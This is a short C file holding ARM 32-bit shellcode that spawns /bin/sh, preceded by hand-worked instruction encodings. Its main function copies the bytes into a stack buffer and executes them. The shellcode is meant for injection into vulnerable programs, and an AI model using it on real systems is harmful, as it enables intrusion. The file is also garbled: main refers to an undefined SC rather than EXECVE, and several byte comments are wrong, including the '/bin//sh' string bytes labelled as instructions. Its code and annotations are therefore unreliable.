/*
EXECVE(/bin/sh) arm 32 -> open a shell, in asm, then shellcode following notes
above:
    add  r3, pc, #1
    1110 (always) 00 (data process), 1 (imm value) 0100 (opcode ADD), 0 (S)
    1111 (source, r15, pc), 0011 (dst, r3), 0000 (rot, 0), 00000001 (imm, 1)
    = 11100010100011110011000000000001 = 0xE28F3001= \x01\x30\x8f\xe2
    bx   r3
    1110 (cond, always), 00 ("data proc"), 010010111111111111 (bx/blx),
    0001 (bx), 011 (r3) = 11100001001011111111111100010011 = 0xE12FFF13
    = \x12\xff\x2f\xe1
.thumb
    mov  r0, pc
    010 (high reg class), 001 (special data), 10 mov, 0 (D), 1111 (pc),
    000 (r0) = 0100011001111000 = 0x4678 = \x78\x46
    ...

*/
#include <stdio.h>
#include <string.h>

/* \x is hex, got to have shellcode injected as hex nums */
char *EXECVE = "\x01\x30\x8f\xe2" /* add r3, pc, #1 */
           "\x13\xff\x2f\xe1" /* bx, r3 */
           "\x78\x46\x0e\x30" /* mov r0, pc;  str  r0, [sp, #4] */
           "\x01\x90\x49\x1a" /* subs r1, r1, r1; subs r2, r2, r2 */
           "\x92\x1a\x08\x27" /* movs r7, #8; str r2, [r0, r7] */
           "\xc2\x51\x03\x37" /* adds r7, #3; svc 1 */
           "\x01\xdf\x2f\x62" /* str r7, [r5, #32]; ldr r1, [r5, #100] */
           "\x69\x6e\x2f\x2f" /* ldr r1, [r5 #100]; cmp r7, #0x2f */
           "\x73\x68"; /* ldr r3, [r6 #4] */

int main(void)
{
    char payload[34];

    memcpy(payload, SC, 34);

    fprintf(stdout, "Length: %d\n", strlen(SC));
    (*(void(*)()) payload) ();

return 0;
}
